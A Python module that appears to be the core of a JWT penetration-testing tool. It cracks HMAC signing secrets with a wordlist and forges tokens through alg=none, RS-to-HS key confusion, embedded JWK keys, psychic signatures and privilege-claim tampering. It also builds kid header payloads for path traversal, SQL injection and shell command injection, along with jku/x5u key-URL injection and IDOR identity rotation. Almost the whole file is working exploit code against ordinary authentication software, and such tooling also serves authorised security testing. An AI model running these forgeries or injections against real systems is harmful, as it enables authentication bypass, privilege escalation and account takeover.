"""Core JWT testing primitives — no web deps, usable standalone."""

import base64
import hashlib
import hmac
import json
import time

HMAC_ALGS = {"HS256": hashlib.sha256, "HS384": hashlib.sha384, "HS512": hashlib.sha512}

COMMON_SECRETS = [
    "secret", "password", "123456", "secret123", "changeme", "jwt_secret",
    "jwtsecret", "supersecret", "your-256-bit-secret", "your_secret_key",
    "mysecret", "test", "admin", "key", "private", "public", "development",
    "SECRET", "Secret", "s3cr3t", "secretkey", "SecretKey", "secret_key",
    "HS256", "token", "auth", "api", "appsecret", "app_secret", "debug",
    "default", "demo", "example", "hmac", "jwt", "JWT_SECRET", "keyboard cat",
    "keyboardcat", "letmein", "master", "passw0rd", "qwerty", "root",
    "shhhhh", "signing-key", "symmetric", "temp", "testing", "trustno1",
    "secret123!", "P@ssw0rd", "12345", "1234", "123", "1", "a", "x",
    "your_jwt_secret", "jwt-secret", "jwtSecret", "secret_key_here",
    "thisisasecret", "verysecret", "banana", "monkey", "dragon",
]


def b64e(raw: bytes) -> str:
    return base64.urlsafe_b64encode(raw).rstrip(b"=").decode()


def b64d(s: str) -> bytes:
    return base64.urlsafe_b64decode(s + "=" * (-len(s) % 4))


def parse(token: str) -> dict:
    token = token.strip().replace("Bearer ", "")
    parts = token.split(".")
    out = {"token": token, "valid_structure": False, "header": None, "payload": None,
           "signature": None, "signing_input": None, "errors": []}
    if len(parts) != 3:
        out["errors"].append(f"Expected 3 segments, got {len(parts)}")
        return out
    try:
        out["header"] = json.loads(b64d(parts[0]))
        out["payload"] = json.loads(b64d(parts[1]))
        out["signature"] = parts[2]
        out["signing_input"] = f"{parts[0]}.{parts[1]}"
        out["valid_structure"] = True
    except Exception as e:
        out["errors"].append(str(e))
    return out


def sign_hs(alg: str, signing_input: str, secret) -> str:
    if isinstance(secret, str):
        secret = secret.encode()
    return b64e(hmac.new(secret, signing_input.encode(), HMAC_ALGS[alg]).digest())


def make_token(header: dict, payload, alg_secret=None, raw_payload: str = None) -> str:
    """Build a token. payload=dict → json dump; raw_payload → verbatim JSON (for pollution)."""
    h = b64e(json.dumps(header, separators=(",", ":")).encode())
    if raw_payload is not None:
        p = b64e(raw_payload.encode())
    else:
        p = b64e(json.dumps(payload, separators=(",", ":")).encode())
    si = f"{h}.{p}"
    if str(header.get("alg", "")).lower() == "none":
        return f"{si}."
    if header.get("alg") in HMAC_ALGS:
        return f"{si}.{sign_hs(header['alg'], si, alg_secret or '')}"
    return f"{si}.UNSIGNED-NEEDS-RSA"


def crack(token: str, words) -> dict:
    """Try to crack HS* signature. words = iterable of strings."""
    t = parse(token)
    if not t["valid_structure"]:
        return {"found": False, "error": "invalid token"}
    alg = t["header"].get("alg", "")
    if alg not in HMAC_ALGS:
        return {"found": False, "error": f"{alg} is not an HMAC alg — not crackable this way"}
    si = t["signing_input"].encode()
    digestmod = HMAC_ALGS[alg]
    target = t["signature"]
    tried = 0
    for w in words:
        w = w.strip()
        if not w:
            continue
        tried += 1
        for cand in (w.encode(),):
            if b64e(hmac.new(cand, si, digestmod).digest()) == target:
                return {"found": True, "secret": w, "tried": tried}
    return {"found": False, "tried": tried}


# ---------------- Attack variant builders ----------------

def v_alg_none(token: str):
    t = parse(token)
    out = []
    for algv in ("none", "None", "NONE", "nOnE"):
        h = dict(t["header"], alg=algv)
        h.pop("kid", None)
        out.append({"name": f"alg=none ({algv})", "category": "alg-none",
                    "token": make_token(h, t["payload"])})
    return out


def v_unsigned_tamper(token: str):
    """Modify a privileged-looking claim, keep original signature — tests if sig is checked at all."""
    t = parse(token)
    p = dict(t["payload"])
    for k in ("role", "admin", "is_admin", "isAdmin", "scope", "sub", "user", "username", "uid", "user_id"):
        if k in p:
            if isinstance(p[k], bool):
                p[k] = True
            elif isinstance(p[k], (int, float)):
                p[k] = 1 if p[k] == 0 else p[k]
            elif isinstance(p[k], list):
                p[k] = list(p[k]) + ["admin"]
            else:
                p[k] = "admin"
            break
    h64, p64, sig = t["token"].split(".")
    newp = b64e(json.dumps(p, separators=(",", ":")).encode())
    return [{"name": "unsigned tamper (priv claim→admin, orig sig)", "category": "no-verify",
             "token": f"{h64}.{newp}.{sig}", "tampered_claim": p}]


def v_empty_sig(token: str):
    t = parse(token)
    h64, p64, _ = t["token"].split(".")
    return [{"name": "empty signature", "category": "no-verify", "token": f"{h64}.{p64}."},
            {"name": "garbage signature", "category": "no-verify", "token": f"{h64}.{p64}.{b64e(b'AAA')}="}]


def v_expired(token: str):
    t = parse(token)
    p = dict(t["payload"], exp=int(time.time()) - 3600, iat=int(time.time()) - 7200)
    h64, _, sig = t["token"].split(".")
    return [{"name": "expired token (exp -1h, orig sig)", "category": "expiry",
             "token": f"{h64}.{b64e(json.dumps(p, separators=(',', ':')).encode())}.{sig}"}]


def v_confusion(token: str, pem: str):
    """RS256→HS256: sign with the public key as HMAC secret. Variants: PEM bytes, DER bytes."""
    t = parse(token)
    h = dict(t["header"], alg="HS256")
    si = b64e(json.dumps(h, separators=(",", ":")).encode()) + "." + \
         b64e(json.dumps(t["payload"], separators=(",", ":")).encode())
    out = [{"name": "alg confusion RS→HS (PEM bytes as secret)", "category": "confusion",
            "token": f"{si}.{sign_hs('HS256', si, pem.strip().encode())}"}]
    try:
        der = base64.b64decode("".join(
            l for l in pem.strip().splitlines() if "-----" not in l))
        out.append({"name": "alg confusion RS→HS (DER bytes as secret)", "category": "confusion",
                    "token": f"{si}.{sign_hs('HS256', si, der)}"})
    except Exception:
        pass
    return out


def v_pollution(token: str, claim="role", values=("user", "admin")):
    """Duplicate JSON keys in payload — server libs disagree on first-vs-last."""
    t = parse(token)
    p = dict(t["payload"])
    p.pop(claim, None)
    base = json.dumps(p, separators=(",", ":")).rstrip("}")
    dupes = ",".join(f'"{claim}":{json.dumps(v)}' for v in values)
    raw = base + ("," if base != "{" else "") + dupes + "}"
    out = [{"name": f"payload pollution ({claim}={'/'.join(map(str, values))})",
            "category": "pollution", "token": make_token(dict(t["header"]), None, raw_payload=raw)}]
    # header alg pollution: HS256 first, none last (and reverse)
    h = dict(t["header"])
    h.pop("alg", None)
    hbase = json.dumps(h, separators=(",", ":")).rstrip("}")
    for order in (("HS256", "none"), ("none", "HS256")):
        hraw = f"{hbase},\"alg\":\"{order[0]}\",\"alg\":\"{order[1]}\"}}"
        si = b64e(hraw.encode()) + "." + t["token"].split(".")[1]
        out.append({"name": f"header alg pollution ({order[0]}→{order[1]})",
                    "category": "pollution", "token": f"{si}."})
    return out


def v_kid_inject(token: str):
    t = parse(token)
    payloads = [
        ("kid traversal /dev/null", "../../../../../../dev/null", ""),
        ("kid traversal empty file", "../../../../../../dev/null", "AA=="),
        ("kid sqli", "' OR '1'='1", "x"),
    ]
    out = []
    for name, kid, secret in payloads:
        h = dict(t["header"], alg="HS256", kid=kid)
        out.append({"name": name, "category": "kid",
                    "token": make_token(h, t["payload"], alg_secret=secret)})
    return out


def v_jku(token: str, jku_url: str):
    t = parse(token)
    h = dict(t["header"], jku=jku_url)
    si = b64e(json.dumps(h, separators=(",", ":")).encode()) + "." + t["token"].split(".")[1]
    return [{"name": f"jku→{jku_url} (watch for callback)", "category": "jku",
             "token": f"{si}.{b64e(b'placeholder')}"}]


def derive_secret_candidates(token: str, hostname: str = "") -> list:
    """Guess secrets from the token's own claims + target hostname."""
    t = parse(token)
    words = set()
    srcs = []
    if t["valid_structure"]:
        for d in (t["header"], t["payload"]):
            for k in ("iss", "aud", "kid", "sub", "azp", "client_id", "app", "app_id", "tenant"):
                v = d.get(k) if isinstance(d, dict) else None
                if isinstance(v, str):
                    srcs.append(v)
    if hostname:
        srcs.append(hostname)
    import re
    for s in srcs:
        s = s.strip()
        if not s or len(s) > 64:
            continue
        words.add(s)
        for piece in re.split(r"[.\-_/:@]+", s):
            if 2 < len(piece) < 40 and not piece.isdigit():
                words.add(piece)
    out = []
    for w in sorted(words):
        out.append(w)
        out += [w.lower(), w.capitalize(), w.upper(),
                w + "1", w + "123", w + "1234", w + "2024", w + "2025", w + "2026",
                w + "!", w + "secret", w + "_secret", w + "-secret", w + "secret",
                w + "_key", w + "-key", w + "key", "secret" + w, w + "@123"]
    return list(dict.fromkeys(out))


def mutate_words(words):
    out = []
    for w in words:
        w = w.strip()
        if not w:
            continue
        out += [w, w.lower(), w.capitalize(), w.upper(), w + "1", w + "123",
                w + "!", w + "2024", w + "2025", w + "2026", w + "@123"]
    return list(dict.fromkeys(out))


def sign_rs256(signing_input: str, privkey) -> str:
    from cryptography.hazmat.primitives import hashes
    from cryptography.hazmat.primitives.asymmetric import padding
    return b64e(privkey.sign(signing_input.encode(), padding.PKCS1v15(), hashes.SHA256()))


def v_jwk_embed(token: str):
    """CVE-2018-0114 style: embed attacker's own RSA public key as jwk header, sign with its private key."""
    from cryptography.hazmat.primitives.asymmetric import rsa
    t = parse(token)
    if t["header"].get("alg") not in ("RS256", "RS384", "RS512"):
        return []
    key = rsa.generate_private_key(public_exponent=65537, key_size=2048)
    pub = key.public_key().public_numbers()
    jwk = {"kty": "RSA", "kid": "jwtscan", "use": "sig", "alg": "RS256",
           "n": b64e(pub.n.to_bytes((pub.n.bit_length() + 7) // 8, "big")),
           "e": b64e(pub.e.to_bytes((pub.e.bit_length() + 7) // 8, "big"))}
    h = dict(t["header"], alg="RS256", jwk=jwk)
    si = b64e(json.dumps(h, separators=(",", ":")).encode()) + "." + \
         b64e(json.dumps(t["payload"], separators=(",", ":")).encode())
    return [{"name": "jwk embed — attacker's own key (CVE-2018-0114)", "category": "jwk-embed",
             "token": f"{si}.{sign_rs256(si, key)}"}]


def v_psychic(token: str):
    """CVE-2022-21449 (Java <17.0.3/18): ES256 signature with r=0,s=0 accepted as valid."""
    t = parse(token)
    if not t["header"].get("alg", "").startswith("ES"):
        return []
    h64, p64, _ = t["token"].split(".")
    return [{"name": "psychic signature r=0,s=0 (CVE-2022-21449)", "category": "psychic",
             "token": f"{h64}.{p64}.MAYCAQACAQA="},
            {"name": "empty ES signature", "category": "psychic", "token": f"{h64}.{p64}."}]


def v_time_claims(token: str, secret=None):
    t = parse(token)
    now = int(time.time())
    out = []
    cases = [
        ("no exp claim (stripped)", {k: v for k, v in t["payload"].items() if k != "exp"}),
        ("iat far future (+10y)", dict(t["payload"], iat=now + 10 * 365 * 86400)),
        ("nbf future (+1h)", dict(t["payload"], nbf=now + 3600)),
        ("exp far future (+10y)", dict(t["payload"], exp=now + 10 * 365 * 86400)),
        ("exp=0 (epoch)", dict(t["payload"], exp=0)),
        ("exp negative", dict(t["payload"], exp=-1)),
        ("exp huge int (>2^31 overflow)", dict(t["payload"], exp=2**31 + 3600)),
        ("exp as string", dict(t["payload"], exp=str(now + 3600))),
    ]
    h = dict(t["header"])
    signable = h.get("alg") in HMAC_ALGS and secret is not None
    for name, p in cases:
        if signable:
            tok = make_token(h, p, alg_secret=secret)
            suffix = " [signed]"
        else:
            h64, _, sig = t["token"].split(".")
            tok = f"{h64}.{b64e(json.dumps(p, separators=(',', ':')).encode())}.{sig}"
            suffix = " [orig sig]"
        out.append({"name": name + suffix, "category": "time-claims",
                    "token": tok, "signed": signable})
    return out


def v_idor_claims(token: str, secret=None):
    """Rotate identity claims — if signed, tests real IDOR; unsigned, tests sig verification."""
    t = parse(token)
    h = dict(t["header"])
    idkeys = [k for k in ("sub", "user_id", "uid", "user", "username", "id", "email") if k in t["payload"]]
    if not idkeys:
        return []
    out = []
    signable = h.get("alg") in HMAC_ALGS and secret is not None
    for k in idkeys[:2]:
        cur = t["payload"][k]
        variants = []
        if isinstance(cur, int) or (isinstance(cur, str) and cur.isdigit()):
            n = int(cur)
            variants = [("id 1", 1), ("id 0", 0), ("id+1", n + 1), ("id-1", max(0, n - 1))]
        else:
            variants = [("admin", "admin"), ("administrator", "administrator"),
                        ("root", "root"), ("test", "test")]
        for lbl, val in variants[:3]:
            p = dict(t["payload"], **{k: val})
            if signable:
                tok = make_token(h, p, alg_secret=secret)
                suffix = " [signed]"
            else:
                h64, _, sig = t["token"].split(".")
                tok = f"{h64}.{b64e(json.dumps(p, separators=(',', ':')).encode())}.{sig}"
                suffix = " [orig sig — sign with cracked secret for real IDOR test]"
            out.append({"name": f"IDOR {k}→{lbl}{suffix}", "category": "idor",
                        "token": tok, "signed": signable})
    return out


def v_type_confusion(token: str, claim="role"):
    t = parse(token)
    out = []
    cases = [
        ("array", ["admin", "user"]), ("bool true", True), ("int 1", 1),
        ("object", {"admin": True}), ("null", None),
    ]
    for lbl, val in cases:
        p = dict(t["payload"])
        if claim in p or claim == "role":
            p[claim] = val
            h64, _, sig = t["token"].split(".")
            tok = f"{h64}.{b64e(json.dumps(p, separators=(',', ':')).encode())}.{sig}"
            out.append({"name": f"type confusion {claim}={lbl}", "category": "type-confusion",
                        "token": tok})
    return out


def v_aud_iss(token: str, secret=None):
    t = parse(token)
    h = dict(t["header"])
    signable = h.get("alg") in HMAC_ALGS and secret is not None
    out = []
    cases = []
    if "aud" in t["payload"]:
        cases += [("aud removed", {k: v for k, v in t["payload"].items() if k != "aud"}),
                  ("aud wildcard *", dict(t["payload"], aud="*")),
                  ("aud admin-panel", dict(t["payload"], aud="admin"))]
    if "iss" in t["payload"]:
        cases += [("iss removed", {k: v for k, v in t["payload"].items() if k != "iss"}),
                  ("iss evil.com", dict(t["payload"], iss="https://evil.com"))]
    for name, p in cases:
        if signable:
            tok = make_token(h, p, alg_secret=secret)
            suffix = " [signed]"
        else:
            h64, _, sig = t["token"].split(".")
            tok = f"{h64}.{b64e(json.dumps(p, separators=(',', ':')).encode())}.{sig}"
            suffix = " [orig sig]"
        out.append({"name": name + suffix, "category": "aud-iss",
                    "token": tok, "signed": signable})
    return out


def v_kid_cmd(token: str):
    t = parse(token)
    h0 = dict(t["header"], alg="HS256")
    out = []
    for name, kid in [
        ("kid cmd inject ;sleep", "x;sleep 5"),
        ("kid cmd inject pipe", "x|sleep${IFS}5"),
        ("kid cmd inject backtick", "x`sleep 5`"),
        ("kid null byte", "x%00"),
    ]:
        h = dict(h0, kid=kid)
        out.append({"name": name, "category": "kid",
                    "token": make_token(h, t["payload"], alg_secret="x")})
    return out


def v_x5u(token: str, x5u_url: str):
    t = parse(token)
    h = dict(t["header"], x5u=x5u_url)
    si = b64e(json.dumps(h, separators=(",", ":")).encode()) + "." + t["token"].split(".")[1]
    return [{"name": f"x5u→{x5u_url} (watch for callback)", "category": "x5u",
             "token": f"{si}.{b64e(b'placeholder')}"}]


DIGESTINFO_DER = {
    "RS256": bytes.fromhex("3031300d060960864801650304020105000420"),
    "RS384": bytes.fromhex("3041300d060960864801650304020205000430"),
    "RS512": bytes.fromhex("3051300d060960864801650304020305000440"),
}


def pkcs1_v15_em(digest: bytes, alg: str, k: int):
    from gmpy2 import mpz
    T = DIGESTINFO_DER[alg] + digest
    return mpz(int.from_bytes(b"\x00\x01" + b"\xff" * (k - len(T) - 3) + b"\x00" + T, "big"))


def recover_rsa_pubkey(tokens: list, e: int = 65537, log=print) -> dict:
    """Recover RSA public modulus from 2+ RS*-signed JWTs via gcd(s^e - em).
    Returns PEM + verification status. ~20s for 2048-bit keys (first gcd dominates)."""
    import hashlib
    import gmpy2
    from gmpy2 import mpz
    from cryptography.hazmat.primitives.asymmetric import rsa
    from cryptography.hazmat.primitives.serialization import Encoding, PublicFormat

    parsed = []
    alg = None
    for tk in tokens:
        t = parse(tk)
        if not t["valid_structure"]:
            return {"error": "invalid token in input"}
        a = t["header"].get("alg", "")
        if a not in DIGESTINFO_DER:
            return {"error": f"alg {a} not supported — need RS256/384/512"}
        if alg and a != alg:
            return {"error": "mixed algs — use tokens with the same alg"}
        alg = a
        hname = {"RS256": hashlib.sha256, "RS384": hashlib.sha384, "RS512": hashlib.sha512}[a]
        parsed.append({
            "sig": mpz(int.from_bytes(b64d(t["signature"]), "big")),
            "digest": hname(t["signing_input"].encode()).digest(),
        })
    if len(parsed) < 2:
        return {"error": "need at least 2 tokens"}

    for k in (256, 384, 512):  # 2048 / 3072 / 4096 bits
        log(f"trying {k*8}-bit modulus…")
        g = None
        for c in parsed:
            em = pkcs1_v15_em(c["digest"], alg, k)
            diff = pow(c["sig"], e) - em
            if g is None:
                g = int(diff)
            else:
                if g.bit_length() <= k * 8 + 64:
                    diff = diff % g  # once g is small, reduce before gcd
                g = int(gmpy2.gcd(mpz(g), mpz(diff)))
            if g == 0:
                break
        if not g or g == 0:
            continue
        log(f"gcd done ({g.bit_length()} bits), stripping cofactors…")
        for small in range(2, 200000):
            while g % small == 0 and g > small:
                g //= small
        if not (k * 8 - 8 < g.bit_length() <= k * 8):
            continue
        # verify: sig^e mod n must equal em mod n for all tokens
        ok = 0
        for c in parsed:
            em = int(pkcs1_v15_em(c["digest"], alg, k))
            if pow(int(c["sig"]), e, g) == em % g:
                ok += 1
        pem = None
        if ok:
            pub = rsa.RSAPublicNumbers(e, g).public_key()
            pem = pub.public_bytes(Encoding.PEM, PublicFormat.SubjectPublicKeyInfo).decode()
        return {"n_bits": g.bit_length(), "verified": ok, "total": len(parsed),
                "pem": pem, "alg": alg, "e": e,
                "note": "verified against all tokens" if ok == len(parsed)
                        else f"only {ok}/{len(parsed)} verify — may still be n×cofactor; add another token"}
    return {"error": "recovery failed — tokens may use different keys, non-65537 exponent, or nonstandard padding"}


def fetch_jwks_pubkeys(jwks_url: str, timeout=10) -> dict:
    """Fetch a JWKS URL, return PEM public keys per kid (RSA only) + raw jwks."""
    import requests as rq
    from cryptography.hazmat.primitives.asymmetric import rsa
    from cryptography.hazmat.primitives.serialization import Encoding, PublicFormat
    r = rq.get(jwks_url, timeout=timeout)
    jwks = r.json()
    keys = []
    for k in jwks.get("keys", []):
        if k.get("kty") == "RSA" and "n" in k and "e" in k:
            n = int.from_bytes(b64d(k["n"]), "big")
            e = int.from_bytes(b64d(k["e"]), "big")
            pub = rsa.RSAPublicNumbers(e, n).public_key()
            pem = pub.public_bytes(Encoding.PEM, PublicFormat.SubjectPublicKeyInfo).decode()
            keys.append({"kid": k.get("kid"), "alg": k.get("alg"), "pem": pem})
        else:
            keys.append({"kid": k.get("kid"), "kty": k.get("kty"), "pem": None,
                         "note": "non-RSA key — copy x5c/cert manually"})
    return {"keys": keys}


def analyze(token: str) -> list:
    """Passive findings."""
    t = parse(token)
    f = []
    if not t["valid_structure"]:
        return [{"level": "ERROR", "msg": "Not a valid 3-part JWT"}]
    h, p = t["header"], t["payload"]
    alg = h.get("alg", "")
    if alg.lower() == "none":
        f.append({"level": "CRITICAL", "msg": "alg is already 'none'"})
    elif alg.startswith("HS"):
        f.append({"level": "INFO", "msg": f"HMAC alg ({alg}) — crackable; if server also accepts RS, confusion possible"})
    elif alg.startswith(("RS", "ES", "PS")):
        f.append({"level": "INFO", "msg": f"Asymmetric alg ({alg}) — try RS→HS confusion with the public key"})
    if "kid" in h:
        f.append({"level": "WARN", "msg": f"kid present ({h['kid']!r}) — test traversal/SQLi/cmd injection"})
    for k in ("jku", "x5u", "jwk", "x5c"):
        if k in h:
            f.append({"level": "WARN", "msg": f"{k} header present — key-URL injection surface"})
    now = int(time.time())
    if "exp" not in p:
        f.append({"level": "WARN", "msg": "No exp claim — token may never expire"})
    else:
        d = p["exp"] - now
        f.append({"level": "INFO" if d > 0 else "WARN",
                  "msg": f"exp: {'expires' if d>0 else 'EXPIRED'} {abs(d)//60}min {'from now' if d>0 else 'ago'} (lifetime {((p.get('exp',0)-p.get('iat',0))//60) if p.get('iat') else '?'}min)"})
    if isinstance(p.get("iat"), (int, float)) and p["iat"] > now + 300:
        f.append({"level": "WARN", "msg": "iat in the future — clock skew / generation bug"})
    if isinstance(p.get("nbf"), (int, float)) and p["nbf"] > now:
        f.append({"level": "INFO", "msg": "nbf in the future — token not yet valid"})
    if "nbf" not in p:
        f.append({"level": "INFO", "msg": "no nbf — server can't enforce not-before"})
    for k in ("iss", "aud"):
        if k in p:
            f.append({"level": "INFO", "msg": f"{k}={p[k]!r} — test cross-service/token-confusion and removal"})
        else:
            f.append({"level": "WARN", "msg": f"no {k} claim — weaker token binding"})
    if "jti" not in p:
        f.append({"level": "INFO", "msg": "no jti — server likely can't do per-token revocation/replay detection"})
    if len(token) > 4096:
        f.append({"level": "WARN", "msg": f"oversized token ({len(token)}B) — may trip proxies, also potential DoS surface"})
    cands = derive_secret_candidates(token)
    if cands:
        f.append({"level": "INFO", "msg": f"{len(cands)} derived secret candidates will be auto-tried in Crack"})
    if len(token.split(".")[1]) % 4 == 1:
        f.append({"level": "WARN", "msg": "payload b64 length invalid — server may parse leniently"})
    for k in ("role", "admin", "is_admin", "scope", "permissions", "groups"):
        if k in p:
            f.append({"level": "INFO", "msg": f"privilege claim '{k}'={p[k]!r} — forgery target if sig broken"})
    for k in ("email", "name", "phone", "ssn"):
        if k in p:
            f.append({"level": "INFO", "msg": f"PII in token: '{k}'"})
    if not t["signature"]:
        f.append({"level": "WARN", "msg": "Empty signature segment"})
    return f


def build_all_variants(token: str, pubkey_pem=None, jku_url=None, x5u_url=None,
                       pollute_claim="role", pollute_values=("user", "admin"), secret=None):
    variants = []
    variants += v_alg_none(token)
    variants += v_unsigned_tamper(token)
    variants += v_empty_sig(token)
    variants += v_expired(token)
    variants += v_time_claims(token, secret=secret)
    variants += v_idor_claims(token, secret=secret)
    variants += v_aud_iss(token, secret=secret)
    variants += v_type_confusion(token, pollute_claim)
    variants += v_pollution(token, pollute_claim, tuple(pollute_values))
    variants += v_kid_inject(token)
    variants += v_kid_cmd(token)
    variants += v_psychic(token)
    variants += v_jwk_embed(token)
    if pubkey_pem:
        variants += v_confusion(token, pubkey_pem)
    if jku_url:
        variants += v_jku(token, jku_url)
    if x5u_url:
        variants += v_x5u(token, x5u_url)
    return variants
